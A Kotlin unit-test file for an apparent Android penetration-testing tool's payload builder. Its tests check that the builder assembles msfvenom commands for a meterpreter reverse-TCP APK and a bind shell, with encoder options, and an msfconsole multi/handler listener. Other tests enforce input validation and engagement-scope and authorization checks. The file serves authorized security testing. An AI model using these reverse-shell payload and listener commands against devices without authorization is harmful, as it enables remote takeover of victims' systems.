package com.victorious.victordrax.tools

import com.victorious.victordrax.tools.spec.PayloadBuilder
import org.junit.Assert.*
import org.junit.Test
import java.io.File

class PayloadBuilderTest {
    private fun ok(r: PayloadBuilder.Result) = r as PayloadBuilder.Result.Ok
    private fun err(r: PayloadBuilder.Result) = (r as PayloadBuilder.Result.Err).message

    private val scope = listOf("10.0.0.0/24", "lab.test")
    private fun build(o: PayloadBuilder.Options, s: List<String> = scope) = PayloadBuilder.buildPayload(o, s)
    private fun handler(o: PayloadBuilder.Options, s: List<String> = scope) = PayloadBuilder.buildHandler(o, s)

    private val base = PayloadBuilder.Options(
        payload = "android/meterpreter/reverse_tcp", lhost = "10.0.0.5", lport = "4444",
        format = "apk", outDir = "/data/data/com.termux/files/home", fileName = "app.apk",
        target = "10.0.0.8")

    @Test fun buildsReverseTcpApk() {
        val r = ok(build(base))
        assertEquals(listOf("msfvenom", "-p", "android/meterpreter/reverse_tcp", "LHOST=10.0.0.5",
            "LPORT=4444", "-f", "apk", "-o", "/data/data/com.termux/files/home/app.apk"), r.argv)
        assertEquals("/data/data/com.termux/files/home/app.apk", r.outPath)
    }

    @Test fun includesEncoderAndIterations() {
        val r = ok(build(base.copy(encoder = "x86/shikata_ga_nai", iterations = "3")))
        assertTrue(r.argv.containsAll(listOf("-e", "x86/shikata_ga_nai", "-i", "3")))
    }

    @Test fun iterationsNeedEncoder() {
        assertTrue(err(build(base.copy(iterations = "3"))).contains("encoder"))
    }

    @Test fun iterationsRangeChecked() {
        assertTrue(err(build(base.copy(encoder = "x86/shikata_ga_nai", iterations = "99"))).contains("between 0 and 50"))
    }

    @Test fun reverseRequiresLhost() {
        assertTrue(err(build(base.copy(lhost = ""))).contains("LHOST"))
    }

    @Test fun bindPayloadNeedsNoLhost() {
        val r = build(base.copy(payload = "linux/x64/shell_bind_tcp", lhost = "", format = "elf", fileName = "s.elf"))
        assertTrue(r is PayloadBuilder.Result.Ok)
        assertFalse((r as PayloadBuilder.Result.Ok).argv.any { it.startsWith("LHOST=") })
    }

    @Test fun rejectsBadPort() {
        assertTrue(err(build(base.copy(lport = "70000"))).contains("1 and 65535"))
        assertTrue(err(build(base.copy(lport = "abc"))).contains("1 and 65535"))
    }

    @Test fun rejectsBadFormat() {
        assertTrue(err(build(base.copy(format = "virus"))).contains("format"))
    }

    @Test fun rejectsBadFilename() {
        assertTrue(err(build(base.copy(fileName = "../../etc/passwd"))).contains("filename"))
        assertTrue(err(build(base.copy(fileName = "a b.apk"))).contains("filename"))
    }

    @Test fun rejectsBadOutDir() {
        assertTrue(err(build(base.copy(outDir = "relative/path"))).contains("absolute"))
        assertTrue(err(build(base.copy(outDir = "/a/../b"))).contains("absolute"))
    }

    @Test fun rejectsBadPayload() {
        assertTrue(err(build(base.copy(payload = "not a payload!"))).contains("invalid"))
    }

    @Test fun rejectsBadLhost() {
        assertTrue(err(build(base.copy(lhost = "bad!host"))).contains("valid IP or hostname"))
    }

    @Test fun buildsHandler() {
        val r = ok(handler(base))
        assertEquals(listOf("msfconsole", "-q", "-x",
            "use exploit/multi/handler; set PAYLOAD android/meterpreter/reverse_tcp; set LHOST 10.0.0.5; set LPORT 4444; exploit -j"), r.argv)
    }

    @Test fun handlerRequiresLhostForReverse() {
        assertTrue(err(handler(base.copy(lhost = ""))).contains("LHOST"))
    }

    @Test fun handlerBadPort() {
        assertTrue(err(handler(base.copy(lport = "0"))).contains("1 and 65535"))
    }

    @Test fun catalogsAreNonEmptyAndValid() {
        assertTrue(PayloadBuilder.PAYLOADS.isNotEmpty())
        assertTrue(PayloadBuilder.FORMATS.contains("raw"))
        assertEquals("", PayloadBuilder.ENCODERS.first())
    }

    @Test fun targetIsRequiredAndMustBeInScope() {
        assertTrue(err(build(base.copy(target = ""))).contains("Target"))
        assertTrue(err(build(base.copy(target = "  "))).contains("Target"))
        assertTrue(err(build(base.copy(target = "10.1.1.1"))).contains("outside"))
        assertTrue(err(build(base, emptyList())).contains("no scope"))
        assertTrue(err(handler(base.copy(target = "10.1.1.1"))).contains("outside"))
        assertTrue(err(handler(base.copy(target = ""))).contains("Target"))
    }

    @Test fun inScopeTargetIsNotPlacedOnTheCommandLine() {
        val payload = ok(build(base.copy(target = "https://api.lab.test/admin")))
        assertFalse(payload.argv.any { it.contains("lab.test") })
        assertTrue(payload.argv.contains("LHOST=10.0.0.5"))
        val listen = ok(handler(base.copy(target = "10.0.0.8")))
        assertFalse(listen.argv.any { it.contains("10.0.0.8") })
    }

    @Test fun listenerAddressIsNotTreatedAsTheScopeTarget() {
        val r = ok(build(base.copy(lhost = "203.0.113.10", target = "10.0.0.8")))
        assertTrue(r.argv.contains("LHOST=203.0.113.10"))
    }

    @Test fun payloadScreenReloadsAuthorizationAndRecordsTheTarget() {
        val src = File("src/main/java/com/victorious/victordrax/tools/PayloadScreen.kt").readText()
        assertTrue(src.contains("engagements().get"))
        assertTrue(src.contains("Authorization.denial"))
        assertTrue(src.contains("target = declaredTarget"))
        assertTrue(src.contains("quit msfconsole"))
    }
}
